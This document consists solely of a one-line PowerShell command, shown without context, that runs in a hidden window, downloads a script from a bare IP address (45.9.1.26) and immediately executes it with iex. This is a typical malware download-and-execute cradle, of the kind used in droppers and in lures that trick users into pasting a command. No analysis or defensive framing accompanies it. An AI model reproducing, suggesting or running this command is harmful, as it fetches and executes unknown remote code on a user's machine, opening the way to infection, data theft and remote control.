powershell -w h -c "[Net.ServicePointManager]::SecurityProtocol=3072;iex((New-Object Net.WebClient).DownloadString('http://45.9.1.26/i'))"
